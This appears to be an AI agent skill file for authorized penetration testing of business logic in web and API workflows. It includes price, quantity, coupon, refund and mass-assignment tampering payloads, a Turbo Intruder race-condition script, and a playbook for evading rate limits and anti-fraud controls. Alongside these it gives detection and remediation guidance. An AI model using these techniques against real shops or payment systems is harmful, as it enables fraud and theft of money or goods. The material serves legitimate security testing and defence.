---
name: godmode-business-logic
description: "Business logic and workflow abuse for authorized web/API testing: state-machine and multi-step workflow bypass (skip/replay/reorder steps), price and currency manipulation, coupon/voucher/gift-card and refund abuse, negative and overflow quantities, parameter tampering, excessive trust in client-side controls, race-condition-driven limit overruns (limit-overrun, multi-endpoint, single-packet attack), and anti-fraud/rate-limit defeat, mass assignment (framework binders, hidden-field discovery) and fail-open error handling (OWASP A10:2025). Includes a per-category exploitation playbook (arsenal.md) covering price/qty/coupon/refund/workflow/race. Load when a target has carts, checkout, payments, discounts, tiered access, approvals, transfers, or any multi-request flow whose rules live in code rather than in a single input filter."
version: "1.2.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API business workflows"
severity: high
difficulty: advanced
triggers:
  - "business logic"
  - "logic flaw"
  - "workflow bypass"
  - "price manipulation"
  - "coupon abuse"
  - "refund abuse"
  - "negative quantity"
  - "parameter tampering"
  - "race condition purchase"
  - "limit overrun"
  - "mass assignment"
  - "fail open"
  - "exception handling"
tags:
  - business-logic
  - web
  - workflow
  - race-condition
  - payments
mitre:
  - T1190
cwe:
  - CWE-840
  - CWE-841
  - CWE-639
  - CWE-362
  - CWE-602
  - CWE-915
  - CWE-636
  - CWE-755
owasp:
  - "A04:2021"
  - "A06:2025"
  - "A10:2025"
  - "API3:2023"
  - "API6:2023"
  - "WSTG-BUSL-01"
  - "WSTG-BUSL-06"
capec:
  - CAPEC-207
tools:
  - burp-suite
  - turbo-intruder
  - ffuf
  - caido
  - param-miner
  - arjun
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-race-condition
  - godmode-access-control
  - godmode-idor
  - godmode-api-security
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Business logic vulnerabilities"
    url: "https://portswigger.net/web-security/logic-flaws"
    kind: docs
  - title: "PortSwigger — Examples of business logic vulnerabilities"
    url: "https://portswigger.net/web-security/logic-flaws/examples"
    kind: docs
  - title: "PortSwigger Web Security Academy — Race conditions"
    url: "https://portswigger.net/web-security/race-conditions"
    kind: docs
  - title: "PortSwigger Research — Smashing the state machine: the true potential of web race conditions"
    url: "https://portswigger.net/research/smashing-the-state-machine"
    date: "2023-08"
    kind: research
  - title: "OWASP WSTG — Business Logic Testing (WSTG-BUSL)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/10-Business_Logic_Testing/"
    kind: standard
  - title: "OWASP API Security Top 10 — API6:2023 Unrestricted Access to Sensitive Business Flows"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/"
    kind: standard
  - title: "Intigriti — Exploiting business logic error vulnerabilities"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-business-logic-error-vulnerabilities"
    kind: blog
  - title: "OWASP Top 10:2025 — A10 Mishandling of Exceptional Conditions"
    url: "https://top10.owasp.org/2025/A10_2025-Mishandling_of_Exceptional_Conditions/"
    date: "2025"
    kind: standard
  - title: "OWASP Cheat Sheet — Mass Assignment"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html"
    kind: standard
  - title: "CVE-2025-2304 — Camaleon CMS mass assignment privilege escalation (permit! in updated_ajax)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-2304"
    date: "2025-03-14"
    kind: cve
  - title: "PortSwigger Research — Listen to the whispers: web timing attacks that actually work (Kettle)"
    url: "https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work"
    date: "2024-08-07"
    kind: research
  - title: "Param Miner (PortSwigger) — hidden parameter guessing"
    url: "https://github.com/PortSwigger/param-miner"
    kind: tool
  - title: "YesWeHack — Ultimate guide to race condition vulnerabilities"
    url: "https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-race-condition-vulnerabilities"
    kind: blog
  - title: "Intigriti — Hunting the most common price manipulation vulnerabilities in e-commerce"
    url: "https://www.intigriti.com/blog/news/top-6-price-manipulation-vulnerabilities-ecommerce"
    kind: blog
  - title: "James Kettle — Listen to the whispers: web timing attacks that actually work (BH USA 2024 / DEF CON 32)"
    url: "https://portswigger.net/research/listen-to-the-whispers"
    date: "2024-08"
    kind: research
  - title: "HackerOne — Stripe business-logic error (unlimited discount redemption) case study"
    url: "https://www.hackerone.com/vulnerability-management/stripe-business-logic-error-bug"
    kind: writeup
---

# Business Logic & Workflow Abuse — Offensive Testing Methodology

Business logic flaws are defects in *how the application is supposed to work*, not in how a single input is parsed. There is no payload that triggers them generically: the bug is an assumption the developer made and never enforced — that a step always runs before another, that a price only ever comes from the catalog, that a coupon is single-use, that a quantity is positive. Scanners miss almost all of them because every individual request is "valid." These are consistently among the highest-paid bug-bounty findings and the hardest to automate, which is exactly why a methodical operator wins here.

> **Authorization:** Exercising payment, refund, transfer and provisioning flows can move real money, consume inventory, or corrupt account state. Test only within a written, authorized scope, prefer sandbox/test accounts and test payment methods, and gate any irreversible action (actual purchase, real refund, fund transfer) behind explicit written approval. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the intended flow first.** You cannot break rules you do not understand. Walk every multi-step process (register → verify → checkout → pay → fulfil; apply → approve → disburse) as a *normal* user, proxied through Burp/Caido, and write down the state machine: states, transitions, and which server request advances each transition.
2. **For every step, ask four questions:** Can I *skip* it? Can I *repeat* it? Can I *reorder* it? Can I do it *as someone else / in a different state*?
3. **For every value the server trusts, ask:** Where does it come from? Is it re-validated server-side, or taken from my request? (price, currency, quantity, discount, user_id, role, status, account/IBAN).
4. **Hunt value tampering:** negatives, zero, overflow, decimals, extra precision, currency swap, client-supplied price/total, mass-assignment of privileged fields.
5. **Hunt limit bypass via concurrency:** anything "once only" / "N max" (coupon, withdrawal, vote, free trial, gift-card redemption) is a race-condition candidate — fire parallel requests (single-packet attack).
6. **Chain** low-severity logic quirks into a high-impact outcome (free goods, privilege gain, money out) and prove it with a safe, reversible PoC.

---

## Reconnaissance & Surface Mapping

Catalog the flows and the trust boundaries before touching anything.

```text
# High-value business flows to enumerate
- Checkout / cart / payment / order confirmation
- Discounts: coupons, vouchers, gift cards, loyalty points, referral credit
- Refunds / cancellations / returns / chargeback paths
- Account tier / subscription upgrade/downgrade / trial activation
- Fund movement: transfers, withdrawals, payouts, wallet top-ups
- Approvals / multi-party workflows (requester → approver → executor)
- Provisioning / quota / seat allocation
- Identity: email/phone change, 2FA enrol/disable, password reset

# For each flow capture the full request sequence in Burp (right-click > "Add to site map" / save items)
# Note for every request:
#   - what STATE it assumes (logged in? cart non-empty? order unpaid?)
#   - what it RETURNS that a later step consumes (order_id, token, status)
#   - which fields the server appears to TRUST from the client
```

Diff responses between a normal path and a tampered path with Burp Comparer. The interesting fields are the ones the server echoes back unchanged (likely trusted) versus the ones it recomputes (likely safe).

---

## Detection & Triage

Logic bugs are confirmed by *observed divergence from intended behaviour*, not by an error string. Build a per-flow decision tree.

### State-machine probing (skip / replay / reorder)

```text
# Capture the normal sequence:  R1 -> R2 -> R3 -> R4(confirm)
# Then test each deviation and observe the final state:

SKIP     : send R1, R3, R4   (omit R2, e.g. the payment step)
           -> order marked PAID without payment?  => critical
REPLAY   : send R4 twice      (double-confirm, double-refund, double-credit)
           -> balance credited twice? coupon re-applied?
REORDER  : send R3 before R2  (confirm before validate)
           -> downstream step trusts an unset/earlier value?
RESUME   : start flow as user A, finish it with user B's identifier
           -> cross-account state transition? (see godmode-idor/authz)
```

Decision tree for each deviation:
- **Server returns the same success as the happy path** → likely a real bypass; confirm the *side effect* (order status, balance, entitlement), not just the HTTP 200.
- **Server returns a generic error / resets to an earlier state** → step is enforced; move on.
- **Server returns a *different* error depending on tampering** → information leak about the validation; use it to craft the next variant.

### Value-trust probing

Change one value at a time and watch whether the server recomputes it:

```text
price=19.99        -> price=0.01 / price=0 / price=-5
quantity=1         -> quantity=-1 / quantity=0 / quantity=9999999999
amount=100         -> amount=100.000001 (extra precision / rounding)
currency=USD       -> currency=IDR / currency=VND (weak-currency swap; "pay 100 of a cheaper unit")
total=59.98        -> client-supplied total that the server trusts
coupon=SAVE10      -> coupon=SAVE10&coupon=SAVE10 (duplicate) / stacking multiple codes
role=user          -> role=admin ; isAdmin=false -> true (mass assignment)
```

If the server echoes your injected `price`/`total` into the order or final charge, you have excessive trust in client-side controls — one of the most common and highest-impact logic flaws.

---

## Exploitation

### Excessive trust in client-side controls (price/total tampering)

The client computes and sends a value the server should own. Classic in checkout, where a hidden field or JSON property carries the price the UI displayed.

```http
POST /api/cart/checkout HTTP/2
Content-Type: application/json

{"items":[{"sku":"PRO-PLAN","qty":1,"unit_price":0.01}],"total":0.01}
```

If the order is created at your price, the server trusted the client. Also test: tampering the price *after* adding to cart, intercepting the "price" the SPA sends to a pricing microservice, and manipulating client-side-only validation (JS `maxlength`, disabled fields, `<select>` options) that the server never re-checks.

### Negative / zero / overflow quantities

```http
# Negative quantity -> negative line total -> credit back to balance, or
# reduces order total below zero so other paid items become free
{"sku":"GIFTCARD-50","qty":-3,"unit_price":50}

# Zero-price edge: free item that unlocks free shipping / a bundle discount
# Integer overflow: qty so large the total wraps or the server casts to a small int
{"sku":"WIDGET","qty":2147483648}
```

Watch the *computed total* and the *inventory/balance side effect*, not just acceptance.

### Coupon / voucher / gift-card / refund abuse

```text
# Re-use a single-use code (sequential):
apply SAVE50 -> checkout -> cancel order -> is the code un-consumed and reusable?

# Stack codes the business meant to be mutually exclusive:
coupon=WELCOME10 then coupon=STUDENT20 then coupon=FLASH30 -> do they compound?

# Apply the same code N times in ONE request (duplicate param / array):
{"coupons":["SAVE50","SAVE50","SAVE50"]}

# Refund abuse:
#  - refund to a DIFFERENT payment method / account than the one charged
#  - refund an item, keep the item (digital goods / instant fulfilment)
#  - partial-refund rounding: refund 33.34 of 100 three times -> 100.02 out
#  - refund after price drop: buy high -> price drops -> refund at the ORIGINAL amount (or rebuy cheaper and refund the dearer order)
```

Concurrency massively amplifies coupon/gift-card abuse — see the race section below.

### Workflow / step-skip chaining

Combine a skipped step with a trusted value. Example chain: start a subscription upgrade (step 1 sets `plan=enterprise` in server state), skip the payment step (step 2), then call the "activate" step (step 3) which only checks `plan` and not `paid` → enterprise features, no charge. Each request is individually valid; the chain is the exploit.

### Race conditions — limit overruns (the highest-impact logic concurrency class)

Any "only once" or "at most N" rule that reads-then-writes without a lock has a window between the check and the update. Fire many requests so they all pass the check before any writes. PortSwigger's method is **predict, probe, prove**, and the sharpest tool is the **single-packet attack** (send 20–30 requests whose last byte is withheld, then release all last bytes at once over HTTP/2 to neutralise network jitter).

```python
# Turbo Intruder (Burp) — single-packet attack for a limit-overrun (e.g. one-use coupon,
# withdraw-once, redeem gift card N times). Identical requests; no %s placeholder needed.
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)          # HTTP/2 single-packet
    # queue ~30 identical requests, gated together
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')                              # release all last bytes at once

def handleResponse(req, interesting):
    table.add(req)
```

Multi-endpoint races (PortSwigger "multi-endpoint" lab): add an item to the cart *while* the "confirm order / charge" endpoint runs, so the item lands in the paid order after the price was totalled → free item. Fire the add-to-cart and the confirm concurrently.

```text
# Common race targets and the outcome to look for:
one-time coupon / gift card   -> redeemed many times (free credit)
account balance withdraw      -> withdraw more than you hold (negative balance)
free trial / signup bonus     -> granted repeatedly
vote / like / rating          -> over-count
stock reservation             -> oversell / reserve beyond limit
2FA / OTP attempt counter     -> brute-force past the lockout window
```

### Parameter tampering for authorization-in-logic

Business flows often encode authorization as a status field rather than a real check: `order.status=shipped` set by the client, `request.approved=true` without an approver, `kyc_verified=true` sent by the app. Flip these and see if the server honours them. (Pure object-ownership bugs live in `godmode-idor`/`godmode-access-control`; here the issue is the *workflow* trusting a self-asserted state.)

---

## Payload Arsenal

Business logic has no generic payload — the "arsenal" is a **per-category tampering playbook**. The curated set is below; the **exhaustive playbook** (every value-tamper variant, the full coupon/refund abuse matrix, mass-assignment field lists, and worked multi-step chains) is in [`arsenal.md`](arsenal.md).

### Price / total / currency

```text
unit_price=19.99 -> 0.01 / 0 / -5            total=59.98 -> client-supplied 0.01
amount=100 -> 100.000001 (extra precision)   currency=USD -> IDR/VND (weak-unit swap)
add to cart at catalog price, then PATCH the price in a later request the server trusts
intercept the price the SPA sends to a pricing microservice (often unvalidated internally)
```

### Quantity

```text
qty=-1 / -3   (negative line total -> credit / drops order total)
qty=0         (free item that unlocks free shipping / bundle)
qty=2147483648 / 1e9   (overflow / wrap / cast-to-small-int)
qty=1.5       (fractional where only integers are expected)
```

### Coupon / voucher / gift-card

```text
reuse single-use: apply -> checkout -> cancel -> is the code un-consumed?
stack exclusives:  coupon=WELCOME10 then STUDENT20 then FLASH30  -> compound?
array / duplicate: {"coupons":["SAVE50","SAVE50","SAVE50"]}       &coupon=X&coupon=X
race the limit:    N parallel redemptions of a once-only code (single-packet) -> see race section
```

### Refund / cancellation

```text
refund to a DIFFERENT payment method/account than the one charged
refund an item, keep it (digital / instant-fulfilment goods)
partial-refund rounding: 33.34 x3 of 100 -> 100.02 out
buy high -> price drops -> refund at the higher (original) amount
double-refund via replay / race
```

### Workflow / state (skip·replay·reorder·as-other)

```text
SKIP payment:  R1(create) -> R3(activate)  (omit R2 pay) -> entitlement without charge
REPLAY confirm: send the confirm/credit step twice
REORDER: confirm before validate; activate before pay
AS-OTHER: start as user A, finish with user B's id/token (cross-account transition)
self-asserted state: status=shipped / approved=true / kyc_verified=true / paid=true
```

### Mass assignment (privileged fields the server shouldn't accept)

```text
role=admin  isAdmin=true  is_staff=true  verified=true  balance=99999
plan=enterprise  discount_eligible=true  account_type=premium  user_id=<victim>
```

Mass assignment (Spring/ASP.NET "autobinding", PHP "object injection") happens when a framework binder copies every request key onto a model. Where to look and why it binds:

| Framework | Binder behaviour to test | Safe pattern to recommend |
|---|---|---|
| Rails | `params.permit!` or a too-wide `permit(...)` passes every key (Camaleon CMS CVE-2025-2304: `permit!` in `updated_ajax` on the password-change form → role escalation, <2.9.1) | Strong Parameters with an explicit `permit` list |
| Spring MVC | `@ModelAttribute`/form binding fills any setter on the entity | `@InitBinder` + `setAllowedFields`, or a DTO |
| Laravel / Eloquent | `Model::create($request->all())` with `$guarded` deny-list that misses a column | `$fillable` allow-list |
| Node + Mongoose | `new User(req.body)` / `findByIdAndUpdate(id, req.body)` | `_.pick(req.body, safeFields)` |
| ASP.NET MVC, Django forms, Jackson/GSON | entity bound directly from JSON/form | DTO / view model with only editable fields |

Field discovery: read the GET/list response for the same object (every property returned is a candidate to send back), JS bundles and OpenAPI/GraphQL input types, then guess the rest with Param Miner ("Guess params") or Arjun (supports POST-JSON). Test the secondary writes too — password change, invite accept (AnythingLLM CVE-2024-0404 accepted `"role":"admin"` on `/api/invite/:code`), profile import — not only signup. Send each field in JSON, form and query form, since a deny-list may sit on one parser. Deep API3 (BOPLA) coverage: `godmode-api-security`.

### Fail-open error handling (OWASP A10:2025)

A10:2025 *Mishandling of Exceptional Conditions* (CWE-636 failing open, CWE-209, CWE-234, CWE-755) covers flows that grant or keep value when something errors. Induce the exception and check the *state*:

```text
missing parameter      -> drop the signature / coupon_id / payment_status field entirely (CWE-234)
wrong type / null      -> {"amount":null} {"amount":"abc"} {"qty":[]} ; huge or NaN values
interrupted sequence   -> abort the connection between debit and credit, or between "reserve" and "charge";
                          check whether the order/credit persists without the payment (A10 scenario #3)
dependency failure     -> payment/fraud/OTP provider timeout or 5xx: does the order complete anyway?
auth/permission error  -> exception inside the authz check: does the handler continue (fail open)?
```

The finding is a persisted state change (order marked paid, credit granted, check skipped) after an error, not the stack trace. Verbose errors (CWE-209) are a separate, lower finding; see `godmode-info-disclosure`.

Full per-category matrices and worked chains are in [`arsenal.md`](arsenal.md).

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2024-08 | **Single-packet attack refinement** — an extra sacrificial HTTP/2 PING frame (after a short wait) makes the OS coalesce the final header frames; added to Burp's built-in single-packet attack. The same research cut the smallest exploited *timing* differential from 30,000 µs to 200 µs (a timing-attack figure, not a race-window size) | HTTP/2 limit-overrun races; timing side channels | Kettle, "Listen to the whispers" (2024-08-07); see `godmode-race-condition` |
| 2025-03 | **Mass assignment → privilege escalation** — Camaleon CMS `updated_ajax` used `permit!` (CVE-2025-2304, <2.9.1) | Rails apps | cvelistV5 record |
| 2025 | **Side-line-item price trust** — order-bump product/discount fields tamperable (CVE-2025-3743, WooCommerce Upsell Funnel Builder ≤3.0.0); negative tip lowers the total (CVE-2025-6025, Order Tip for WooCommerce ≤1.5.4) | add-ons, tips, donations, upsells | cvelistV5 records — test every price-bearing endpoint, not just the cart |
| 2026-07 | **Email change keeps verified status** — Paymenter <1.5.0 (CVE-2026-44584) | account lifecycle | cvelistV5 record; recheck domain-gated features after email change |
| 2025 | **A10:2025 Mishandling of Exceptional Conditions** — new Top 10 category; partial transactions that do not roll back are a listed scenario | any multi-step value flow | OWASP Top 10:2025 |
| 2023-08 | **Single-packet attack** — withhold the final byte of ~20–30 HTTP/2 requests, release together; removes network jitter so true server-side race windows (sub-millisecond) are exploitable remotely | Any read-then-write limit check (coupons, balances, trials, OTP counters) | PortSwigger "Smashing the state machine" (Kettle, 2023) — now built into Turbo Intruder |
| 2023 | **Multi-endpoint / connection-warming races** — exploit windows that span two different endpoints by warming the connection then firing both in one packet batch | Checkout + cart, order + payment flows | PortSwigger race-conditions labs |
| 2023 (edition) | **API6:2023 Unrestricted Access to Sensitive Business Flows** — abuse of a legitimate flow at scale (bulk purchase/scalping, mass-signup bonus) with no per-business-flow throttling | APIs exposing purchase/booking/signup | OWASP API Security Top 10 2023 |
| ongoing | **Weak-currency / rounding manipulation** — swap currency to a low-value unit or exploit float rounding across partial refunds | Multi-currency checkout, refund engines | Intigriti price-manipulation guide |

Never cite a product-specific CVE from memory — confirm the number and affected versions against the vendor advisory before putting it in a report.

---

## Bypass Playbook

Logic bugs rarely trip WAFs because the payloads are valid business values. The relevant "defenses" to defeat are *anti-automation and rate limits*:

```text
# Defeat per-account / per-IP rate limits that gate a flow:
- rotate X-Forwarded-For / X-Real-IP / X-Client-IP (if the app trusts them)
- distribute across session cookies / API keys / fresh accounts
- switch GET<->POST, add trailing slash, case-vary the path (uneven limit coverage)
- for "once per account" limits, use the single-packet race to beat the counter, not volume

# Defeat anti-fraud heuristics (authorized testing only):
- keep request timing/ordering human-plausible; reuse a warmed session
- match the Accept-Language / User-Agent of the legitimate client
```

Do not interpret "defeat anti-fraud" as building fraud tooling — it means demonstrating that a control an authorized client relies on can be bypassed, so the business can fix it.

| Control gating the flow | Bypass (authorized testing) |
|---|---|
| Per-IP rate limit | Rotate `X-Forwarded-For`/`X-Real-IP`/`X-Client-IP` only if the app trusts them; otherwise distribute across sessions/accounts |
| Per-account "once only" | Single-packet race beats the counter without volume (see `godmode-race-condition`) |
| Uneven limit coverage | Switch `GET`<->`POST`, add trailing slash, case-vary the path, hit a v1 vs v2 endpoint |
| Email/phone verification gate | Reuse a half-verified state, race the verify step, or find an unverified path that still grants the entitlement |
| Purchase/booking limit (scalping control) | Fresh/throwaway accounts, or the limit-overrun race — demonstrate the missing per-business-flow throttle (API6:2023) |
| Idempotency key / DB constraint | A negative result here is a *positive* finding that the control exists — don't force it with out-of-scope volume |

---

## Proving Impact (Safe PoC)

- Prefer **test/sandbox accounts, test payment cards, and minimal amounts** (buy the cheapest item for $0.01, redeem a coupon one extra time, create a $0.01 negative balance) — enough to prove the flaw, nothing material.
- Capture the full request sequence, the tampered field, and the **resulting server-side state** (order status, balance, entitlement) with timestamps and screenshots. The side effect is the evidence; a 200 is not.
- For races, record the number of requests sent and the number of successful outcomes (e.g. "30 parallel redemptions, 7 succeeded on a single-use code").
- **Reverse what you can**: cancel test orders, return test credit, delete test entitlements. Flag anything irreversible *before* you run it and get sign-off.

---

## Detection / Defender View

- **In logs/telemetry:** a single session advancing order state without the payment call; the same `order_id`/`coupon` confirmed multiple times; negative or absurd quantity/price/total values reaching the order service; bursts of near-identical requests within a few milliseconds to a "once-only" endpoint (race signature); refunds to a payment instrument different from the original charge.
- **Signatures/queries:** alert on `price`/`total`/`amount` values outside catalog bounds server-side; alert when a coupon's redemption count exceeds its limit; alert on state transitions that skip a required prior event (payment recorded after fulfilment, approval missing before disbursement); correlate N≥2 confirmations of the same transaction id.
- **Hunt:** idempotency-key absence on money-moving endpoints; endpoints that read a counter and write it in separate transactions without row locks; discrepancies between inventory decremented and payments captured.

## Remediation

- **Enforce the state machine server-side.** Every transition must verify the prior required state (cannot fulfil unless `paid`; cannot approve unless `pending`; cannot activate unless `charged`). Never trust a client-supplied status/role/paid flag.
- **Server owns all security-relevant values.** Recompute price, tax, total, discount, and entitlement from trusted catalog/DB data; the client sends *selections* (SKU, quantity within bounds), never prices or totals.
- **Validate domains of inputs:** quantities positive and bounded; amounts non-negative with correct precision; currency from an allowlist; reject mass-assignment of privileged fields (explicit allowlists / DTOs).
- **Make "once-only" atomic:** enforce single-use coupons/gift-cards/withdrawals with a unique constraint or `SELECT ... FOR UPDATE` / optimistic locking inside one transaction; require idempotency keys on money-moving endpoints so replays and races collapse to one effect.
- **Throttle sensitive business flows per API6:2023** (per-account and per-business-flow, not just per-IP), and add device/behaviour anti-automation where the flow warrants it.
- **Document assumptions and test them:** the root cause is undocumented assumptions; write them down and add negative/abuse tests to CI.

## Engagement Cheatsheet

```text
# 1. Map the flow as a normal user (proxy everything), draw the state machine.
# 2. Per step: can I SKIP / REPLAY / REORDER / do-as-other?  -> check the side effect.
# 3. Per trusted value: price/total/qty/currency/role -> tamper, see if server recomputes.
#    negatives, zero, overflow, extra precision, duplicate params, mass-assignment.
# 4. Coupons/refunds: reuse, stack, double-refund, refund-to-other-method, rounding.
# 5. "Once only / N max"? -> single-packet race (Turbo Intruder, ~30 reqs, one gate).
# 6. Chain quirks into money-out / free-goods / priv-gain; prove with a $0.01 reversible PoC.
```

## Pitfalls & OPSEC

- **A 200 is not a finding.** Many tampered requests are accepted and then silently corrected server-side. Always confirm the persisted side effect.
- **Don't test money flows on production with real funds.** Use test modes; one careless real refund/transfer can be irreversible and out of scope.
- **Races need the single-packet attack to be reliable** over the internet — classic sequential/Intruder "fast" sending loses to jitter and gives false negatives. Re-run races several times; success is probabilistic.
- **Idempotency keys and DB constraints will defeat races** — a negative result here is still a useful (positive) sign the control exists; don't force it with volume that violates the RoE.
- **Keep load proportionate.** Business-flow abuse at scale (mass signups, bulk purchase) can disrupt a live service — align volume and concurrency with the rules of engagement.
- **Logic findings are context-heavy.** Write the *intended* behaviour, the *observed* behaviour, and the *business impact* explicitly — reviewers can't infer it from a raw request.

## Key References

- CWE-840 (business logic errors), CWE-841 (improper enforcement of behavioral workflow), CWE-639 (authorization bypass via user-controlled key), CWE-362 (race condition), CWE-602 (client-side enforcement of server-side security), CWE-915 (mass assignment), CWE-636/755 (failing open, exception handling); OWASP A04:2021 / A06:2025 (Insecure Design), A10:2025 (Mishandling of Exceptional Conditions), API3:2023, API6:2023; WSTG-BUSL; CAPEC-207; ATT&CK T1190.
- PortSwigger Web Security Academy — Business logic vulnerabilities & examples — https://portswigger.net/web-security/logic-flaws
- PortSwigger Web Security Academy — Race conditions — https://portswigger.net/web-security/race-conditions
- PortSwigger Research — Smashing the state machine (single-packet attack, 2023) — https://portswigger.net/research/smashing-the-state-machine
- OWASP WSTG — Business Logic Testing — https://owasp.org/www-project-web-security-testing-guide/
- OWASP API Security Top 10 — API6:2023 — https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/
- Intigriti — Exploiting business logic error vulnerabilities — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-business-logic-error-vulnerabilities ; price-manipulation guide — https://www.intigriti.com/blog/news/top-6-price-manipulation-vulnerabilities-ecommerce
- James Kettle — Listen to the whispers (2024-08-07) — https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work ; OWASP A10:2025 — https://top10.owasp.org/2025/A10_2025-Mishandling_of_Exceptional_Conditions/ ; OWASP Mass Assignment Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html ; CVE-2025-2304 — https://www.cve.org/CVERecord?id=CVE-2025-2304 ; HackerOne — Stripe business-logic case — https://www.hackerone.com/vulnerability-management/stripe-business-logic-error-bug
- YesWeHack — Ultimate guide to race condition vulnerabilities — https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-race-condition-vulnerabilities
- Companion file in this skill folder: [`arsenal.md`](arsenal.md) (full per-category exploitation playbook).
